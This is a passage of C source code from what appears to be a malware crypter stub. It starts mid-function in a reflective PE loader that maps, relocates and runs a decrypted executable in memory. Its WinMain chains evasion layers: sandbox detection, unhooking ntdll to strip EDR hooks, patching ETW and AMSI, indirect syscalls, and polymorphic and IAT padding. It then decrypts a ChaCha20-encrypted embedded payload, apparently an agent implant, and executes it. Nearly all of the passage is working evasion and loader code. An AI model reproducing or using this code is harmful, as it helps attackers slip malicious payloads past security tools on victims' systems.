            MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    }
    if (status != 0 || !imageBase) {
        DiagLogHex("LOADPE: FAIL NtAlloc image status=", (uint32_t)status);
        return -6;
    }

    LPBYTE base = (LPBYTE)imageBase;
    DiagLogHex("LOADPE: mapped at=", (uint32_t)(uintptr_t)base);

    /* Copy headers (byte-by-byte, no memcpy import) */
    for (DWORD i = 0; i < opt->SizeOfHeaders; i++)
        base[i] = pe_data[i];

    /* Map sections */
    PIMAGE_SECTION_HEADER sections = IMAGE_FIRST_SECTION(nt);
    WORD numSections = nt->FileHeader.NumberOfSections;

    for (WORD i = 0; i < numSections; i++) {
        if (sections[i].SizeOfRawData == 0) continue;
        LPBYTE dst = base + sections[i].VirtualAddress;
        LPBYTE src = pe_data + sections[i].PointerToRawData;
        for (DWORD j = 0; j < sections[i].SizeOfRawData; j++)
            dst[j] = src[j];
    }

    /* Process relocations */
    DiagLog("LOADPE: sections mapped\r\n");
    ULONGLONG delta = (ULONGLONG)base - (ULONGLONG)opt->ImageBase;
    if (delta != 0 && opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size > 0) {
        PIMAGE_BASE_RELOCATION reloc = (PIMAGE_BASE_RELOCATION)(
            base + opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress);

        while (reloc->VirtualAddress > 0) {
            LPBYTE page = base + reloc->VirtualAddress;
            DWORD count = (reloc->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(IMAGE_RELOC_ENTRY);
            IMAGE_RELOC_ENTRY *entries = (IMAGE_RELOC_ENTRY *)((LPBYTE)reloc + sizeof(IMAGE_BASE_RELOCATION));

            for (DWORD i = 0; i < count; i++) {
                if (entries[i].type == IMAGE_REL_BASED_DIR64)
                    *(ULONGLONG *)(page + entries[i].offset) += delta;
                else if (entries[i].type == IMAGE_REL_BASED_HIGHLOW)
                    *(DWORD *)(page + entries[i].offset) += (DWORD)delta;
                else if (entries[i].type == IMAGE_REL_BASED_HIGH)
                    *(WORD *)(page + entries[i].offset) += HIWORD(delta);
                else if (entries[i].type == IMAGE_REL_BASED_LOW)
                    *(WORD *)(page + entries[i].offset) += LOWORD(delta);
            }
            reloc = (PIMAGE_BASE_RELOCATION)((LPBYTE)reloc + reloc->SizeOfBlock);
        }
    }

    /* Resolve imports */
    DiagLog("LOADPE: relocs done\r\n");
    if (opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].Size > 0) {
        PIMAGE_IMPORT_DESCRIPTOR imp = (PIMAGE_IMPORT_DESCRIPTOR)(
            base + opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress);

        while (imp->Name) {
            LPCSTR modName = (LPCSTR)(base + imp->Name);
            HMODULE hMod = pLoadLibraryA(modName);

            if (!hMod) {
                DiagLog("LOADPE: FAIL import DLL: ");
                DiagLog(modName);
                DiagLog("\r\n");
                return -7; /* DLL not found */
            }

            {
                PIMAGE_THUNK_DATA origThunk;
                PIMAGE_THUNK_DATA boundThunk;

                if (imp->OriginalFirstThunk)
                    origThunk = (PIMAGE_THUNK_DATA)(base + imp->OriginalFirstThunk);
                else
                    origThunk = (PIMAGE_THUNK_DATA)(base + imp->FirstThunk);
                boundThunk = (PIMAGE_THUNK_DATA)(base + imp->FirstThunk);

                while (origThunk->u1.AddressOfData) {
#ifdef _WIN64
                    if (origThunk->u1.Ordinal & IMAGE_ORDINAL_FLAG64) {
                        LPCSTR ordinal = (LPCSTR)(origThunk->u1.Ordinal & 0xFFFF);
#else
                    if (origThunk->u1.Ordinal & IMAGE_ORDINAL_FLAG32) {
                        LPCSTR ordinal = (LPCSTR)(origThunk->u1.Ordinal & 0xFFFF);
#endif
                        boundThunk->u1.Function = (ULONG_PTR)pGetProcAddress(hMod, ordinal);
                    } else {
                        PIMAGE_IMPORT_BY_NAME byName = (PIMAGE_IMPORT_BY_NAME)(
                            base + origThunk->u1.AddressOfData);
                        boundThunk->u1.Function = (ULONG_PTR)pGetProcAddress(
                            hMod, (LPCSTR)byName->Name);
                    }
                    if (!boundThunk->u1.Function) {
                        DiagLog("LOADPE: FAIL import func in ");
                        DiagLog(modName);
                        DiagLog("\r\n");
                        return -8; /* Function not found */
                    }
                    origThunk++;
                    boundThunk++;
                }
            }
            imp++;
        }
    }

    DiagLog("LOADPE: imports resolved\r\n");
    /* Update ImageBase in mapped headers */
    {
        PIMAGE_NT_HEADERS mappedNt = (PIMAGE_NT_HEADERS)(base + dos->e_lfanew);
        mappedNt->OptionalHeader.ImageBase = (ULONG_PTR)base;
    }

    /* Update PEB.ImageBaseAddress so GetModuleHandle(NULL) returns the right value */
    GetPeb()->ImageBaseAddress = base;

    /* Set section memory protections via indirect syscalls */
    for (WORD i = 0; i < numSections; i++) {
        DWORD size = sections[i].Misc.VirtualSize;
        if (size == 0) size = sections[i].SizeOfRawData;
        if (size == 0) continue;

        DWORD prot = SectionToProtection(sections[i].Characteristics);
        if (sections[i].Characteristics & IMAGE_SCN_MEM_NOT_CACHED)
            prot |= PAGE_NOCACHE;

        PVOID secAddr = base + sections[i].VirtualAddress;
        SIZE_T secSize = size;
        ULONG oldProt;
        IndirectNtProtectVirtualMemory((HANDLE)-1, &secAddr, &secSize, prot, &oldProt);
    }

    /* Protect headers as read-only */
    {
        PVOID hdrAddr = base;
        SIZE_T hdrSize = opt->SizeOfHeaders;
        ULONG oldProt;
        IndirectNtProtectVirtualMemory((HANDLE)-1, &hdrAddr, &hdrSize, PAGE_READONLY, &oldProt);
    }

    /* Flush instruction cache */
    IndirectNtFlushInstructionCache((HANDLE)-1, NULL, 0);

    /* Register x64 exception handlers (.pdata) so SEH works in loaded PE */
#ifdef _WIN64
    if (opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION].Size > 0) {
        typedef BOOLEAN (WINAPI *fn_RtlAddFunctionTable)(
            PRUNTIME_FUNCTION, DWORD, DWORD64);
        HMODULE hNtdll = pLoadLibraryA("ntdll.dll");
        if (hNtdll) {
            fn_RtlAddFunctionTable pRtlAddFunctionTable =
                (fn_RtlAddFunctionTable)pGetProcAddress(hNtdll, "RtlAddFunctionTable");
            if (pRtlAddFunctionTable) {
                PRUNTIME_FUNCTION funcTable = (PRUNTIME_FUNCTION)(
                    base + opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION].VirtualAddress);
                DWORD numEntries = opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION].Size
                    / sizeof(RUNTIME_FUNCTION);
                pRtlAddFunctionTable(funcTable, numEntries, (DWORD64)base);
            }
        }
    }
#endif

    /* Initialize static TLS (Thread Local Storage) for the loaded PE.
     *
     * The Windows loader normally handles this, but for reflective loading
     * we must manually set up the TEB's ThreadLocalStoragePointer so that
     * __declspec(thread) / __thread variable access works. The CRT accesses
     * static TLS like this:
     *
     *   mov eax, [__tls_index]           ; PE's .tls AddressOfIndex (usually 0)
     *   mov rcx, gs:[0x58]              ; TEB.ThreadLocalStoragePointer
     *   mov rdx, [rcx + rax*8]          ; Module's TLS data block
     *   mov rax, [rdx + offset]         ; Access the TLS variable
     *
     * This is DIFFERENT from dynamic TLS (TlsAlloc/TlsGetValue) which uses
     * TEB.TlsSlots. We must NOT use TlsAlloc here — it's the wrong mechanism.
     *
     * Without this, MinGW CRT's errno, strtok state, rand seed, etc. will
     * crash, killing the process before main() is ever reached.
     */
    if (opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS].Size > 0) {
        DiagLog("LOADPE: TLS init (static)...\r\n");
        PIMAGE_TLS_DIRECTORY tls = (PIMAGE_TLS_DIRECTORY)(
            base + opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS].VirtualAddress);

        /* Read the __tls_index from the PE. For a standalone EXE compiled
         * by MinGW, this is typically 0 (set by the linker). */
        DWORD tlsIndex = 0;
        if (tls->AddressOfIndex)
            tlsIndex = *(DWORD *)(tls->AddressOfIndex);
        DiagLogHex("LOADPE: __tls_index=", tlsIndex);

        /* Calculate TLS data size from the template */
        SIZE_T tlsDataSize = (SIZE_T)(tls->EndAddressOfRawData - tls->StartAddressOfRawData);
        SIZE_T totalTlsSize = tlsDataSize + tls->SizeOfZeroFill;
        DiagLogHex("LOADPE: TLS data size=", (uint32_t)totalTlsSize);

        if (totalTlsSize > 0) {
            /* Allocate TLS data block for this thread */
            PVOID tlsData = NULL;
            SIZE_T tlsAllocSize = totalTlsSize;
            NTSTATUS tlsSt = IndirectNtAllocateVirtualMemory(
                (HANDLE)-1, &tlsData, 0, &tlsAllocSize,
                MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

            if (tlsSt == 0 && tlsData) {
                /* Copy initial TLS template data */
                LPBYTE src = (LPBYTE)tls->StartAddressOfRawData;
                LPBYTE dst = (LPBYTE)tlsData;
                for (SIZE_T j = 0; j < tlsDataSize; j++)
                    dst[j] = src[j];
                /* Zero-fill remainder is already zero from NtAllocate */

                /* Write pointer into TEB.ThreadLocalStoragePointer[__tls_index].
                 * This is the array the CRT reads via gs:[0x58] (x64) / fs:[0x2C] (x86).
                 * The OS loader pre-allocates this array for all loaded modules. */
#ifdef _WIN64
                LPVOID *tlsArray = (LPVOID *)__readgsqword(0x58);
#else
                LPVOID *tlsArray = (LPVOID *)__readfsdword(0x2C);
#endif
                if (tlsArray) {
                    tlsArray[tlsIndex] = tlsData;
                    DiagLog("LOADPE: TLS data written to TEB\r\n");
                } else {
                    DiagLog("LOADPE: WARN TEB TLS array is NULL\r\n");
                }
            }
        }

        /* Call TLS callbacks */
        PIMAGE_TLS_CALLBACK *callbacks = (PIMAGE_TLS_CALLBACK *)tls->AddressOfCallBacks;
        if (callbacks) {
            while (*callbacks) {
                DiagLog("LOADPE: calling TLS callback\r\n");
                (*callbacks)((PVOID)base, DLL_PROCESS_ATTACH, NULL);
                callbacks++;
            }
        }
    }

    /* Save entry point RVA and header size before wiping source buffer
     * (opt points into pe_data, so we must read them first) */
    DWORD entryRVA = opt->AddressOfEntryPoint;
    DWORD sizeOfHeaders = opt->SizeOfHeaders;

    /* Wipe decrypted PE buffer */
    SecureZeroMemory(pe_data, pe_size);

    /* NOTE: Do NOT wipe PE headers before entry — the CRT's mainCRTStartup
     * reads the PE headers (security cookie init, TLS, static initializers).
     * Zeroing + PAGE_NOACCESS here causes an immediate access violation.
     * Header wiping should be done post-CRT-init from within the agent. */

    /* Jump to entry point (mainCRTStartup for EXEs with CRT) */
    DiagLogHex("LOADPE: entry RVA=", entryRVA);
    DiagLogHex("LOADPE: entry addr=", (uint32_t)(uintptr_t)(base + entryRVA));
    DiagLog("LOADPE: jumping to entry\r\n");
    DiagClose();
    typedef int (*entry_point_fn)(void);
    entry_point_fn entry = (entry_point_fn)(base + entryRVA);
    return entry();
}

/* ======================================================================
 * WinMain - GUI subsystem entry point (no console window)
 * ====================================================================== */

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance,
                   LPSTR lpCmdLine, int nCmdShow) {
    (void)hInstance; (void)hPrevInstance; (void)lpCmdLine; (void)nCmdShow;

    DiagInit();
    DiagLog("STUB: entry\r\n");

    /* Verify config was patched */
    if (g_Config.magic != STUB_CONFIG_MAGIC || g_Config.payload_size == 0) {
        DiagLog("STUB: FAIL config magic/size\r\n");
        DiagClose();
        return 0;
    }
    DiagLogHex("STUB: payload_size=", g_Config.payload_size);
    DiagLogHex("STUB: payload_rva=", g_Config.payload_rva);

    /* Layer 0: IAT padding — randomized benign API calls per build */
    iat_padding_init();

    /* Touch padding data to prevent linker stripping */
    padding_touch();

    /* Polymorphic junk code — varies binary layout per build */
    poly_stub_init();
    DiagLog("STUB: iat+poly done\r\n");

    /* Layer 1: Sandbox detection */
#ifndef SKIP_SANDBOX
    DiagLog("STUB: sandbox check...\r\n");
    if (SandboxCheck()) {
        DiagLog("STUB: FAIL sandbox (3+ checks triggered)\r\n");
        DiagClose();
        return 0;
    }
    DiagLog("STUB: sandbox passed\r\n");
#else
    DiagLog("STUB: sandbox SKIPPED\r\n");
#endif

    /* Layer 2: Ntdll unhooking (removes EDR inline hooks) */
    int unhookResult = UnhookNtdll();
    DiagLogHex("STUB: unhook ntdll=", (uint32_t)unhookResult);

    /* Layer 3: ETW patching */
    PatchETW();
    DiagLog("STUB: etw patched\r\n");

    /* Layer 3b: AMSI patching */
    PatchAMSI();
    DiagLog("STUB: amsi patched\r\n");

    /* Layer 4: Initialize indirect syscalls */
    LPBYTE ntdllBase = (LPBYTE)StubGetModuleHandle(FH_NTDLL);
    if (!ntdllBase) {
        DiagLog("STUB: FAIL ntdll not found\r\n");
        DiagClose();
        return 0;
    }
    DiagLogHex("STUB: ntdll base=", (uint32_t)(uintptr_t)ntdllBase);
    if (InitSyscalls(ntdllBase) != 0) {
        DiagLog("STUB: FAIL InitSyscalls\r\n");
        DiagClose();
        return 0;
    }
    DiagLog("STUB: syscalls init OK\r\n");

    /* Get our own image base to calculate .data1 section address */
    LPBYTE selfBase = (LPBYTE)GetPeb()->ImageBaseAddress;
    if (!selfBase) {
        DiagLog("STUB: FAIL selfBase null\r\n");
        DiagClose();
        return 0;
    }
    DiagLogHex("STUB: selfBase=", (uint32_t)(uintptr_t)selfBase);

    /* Locate the encrypted+flattened payload via RVA from config */
    uint8_t *flatPayload = selfBase + g_Config.payload_rva;
    uint32_t payloadSize = g_Config.payload_size;

    /* Allocate buffer for decryption via indirect syscall */
    PVOID decBuf = NULL;
    SIZE_T decSize = payloadSize;
    NTSTATUS status = IndirectNtAllocateVirtualMemory(
        (HANDLE)-1, &decBuf, 0, &decSize,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (status != 0 || !decBuf) {
        DiagLogHex("STUB: FAIL NtAlloc dec status=", (uint32_t)status);
        DiagClose();
        return 0;
    }
    DiagLog("STUB: decBuf allocated\r\n");

    /* Layer 5: Reverse entropy flattening (regenerate pad from seed, XOR) */
    {
        /* Allocate pad buffer on heap via indirect syscall */
        PVOID padBuf = NULL;
        SIZE_T padAllocSize = ENTROPY_PAD_SIZE;
        NTSTATUS padStatus = IndirectNtAllocateVirtualMemory(
            (HANDLE)-1, &padBuf, 0, &padAllocSize,
            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (padStatus != 0 || !padBuf) {
            DiagLogHex("STUB: FAIL NtAlloc pad status=", (uint32_t)padStatus);
            SIZE_T fs = 0;
            IndirectNtFreeVirtualMemory((HANDLE)-1, &decBuf, &fs, MEM_RELEASE);
            DiagClose();
            return 0;
        }

        generate_entropy_pad(g_Config.entropy_seed, (uint8_t *)padBuf, ENTROPY_PAD_SIZE);

        uint8_t *src = flatPayload;
        uint8_t *dst = (uint8_t *)decBuf;
        uint8_t *pad = (uint8_t *)padBuf;
        for (uint32_t i = 0; i < payloadSize; i++) {
            dst[i] = src[i] ^ pad[i % ENTROPY_PAD_SIZE];
        }

        /* Wipe and free pad */
        SecureZeroMemory(padBuf, ENTROPY_PAD_SIZE);
        SIZE_T padFreeSize = 0;
        IndirectNtFreeVirtualMemory((HANDLE)-1, &padBuf, &padFreeSize, MEM_RELEASE);
    }
    DiagLog("STUB: entropy deflat done\r\n");

    /* Layer 6: ChaCha20 decryption (in-place on the de-flattened buffer) */
    {
        uint8_t *temp = (uint8_t *)decBuf;
        /* Copy key/nonce from volatile config to stack */
        uint8_t key[32], nonce[12];
        for (int i = 0; i < 32; i++) key[i] = g_Config.key[i];
        for (int i = 0; i < 12; i++) nonce[i] = g_Config.nonce[i];

        /* Decrypt: we need a second buffer because chacha20 XORs in→out */
        PVOID plainBuf = NULL;
        SIZE_T plainSize = payloadSize;
        status = IndirectNtAllocateVirtualMemory(
            (HANDLE)-1, &plainBuf, 0, &plainSize,
            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (status != 0 || !plainBuf) {
            DiagLogHex("STUB: FAIL NtAlloc plain status=", (uint32_t)status);
            SIZE_T freeSize = 0;
            IndirectNtFreeVirtualMemory((HANDLE)-1, &decBuf, &freeSize, MEM_RELEASE);
            DiagClose();
            return 0;
        }

        chacha20_decrypt(key, nonce, temp, (uint8_t *)plainBuf, payloadSize);
        DiagLog("STUB: chacha20 decrypt done\r\n");

        /* Wipe key, nonce, intermediate buffer */
        SecureZeroMemory(key, sizeof(key));
        SecureZeroMemory(nonce, sizeof(nonce));
        SecureZeroMemory(decBuf, payloadSize);
        SIZE_T freeSize = 0;
        IndirectNtFreeVirtualMemory((HANDLE)-1, &decBuf, &freeSize, MEM_RELEASE);

        /* Verify decrypted PE has valid DOS header */
        {
            uint8_t *p = (uint8_t *)plainBuf;
            DiagLogHex("STUB: PE byte0=", (uint32_t)p[0]);
            DiagLogHex("STUB: PE byte1=", (uint32_t)p[1]);
            if (p[0] != 'M' || p[1] != 'Z') {
                DiagLog("STUB: FAIL MZ check (decrypt bad)\r\n");
                freeSize = 0;
                IndirectNtFreeVirtualMemory((HANDLE)-1, &plainBuf, &freeSize, MEM_RELEASE);
                DiagClose();
                return 0;
            }
        }
        DiagLog("STUB: MZ verified, calling LoadPE\r\n");

        /* Layer 7: Load and execute the decrypted PE */
        int result = LoadPE((uint8_t *)plainBuf, payloadSize);
        DiagLogHex("STUB: LoadPE returned=", (uint32_t)result);

        /* Cleanup (may not be reached if PE takes over) */
        freeSize = 0;
        IndirectNtFreeVirtualMemory((HANDLE)-1, &plainBuf, &freeSize, MEM_RELEASE);

        DiagClose();
        return result;
    }
}
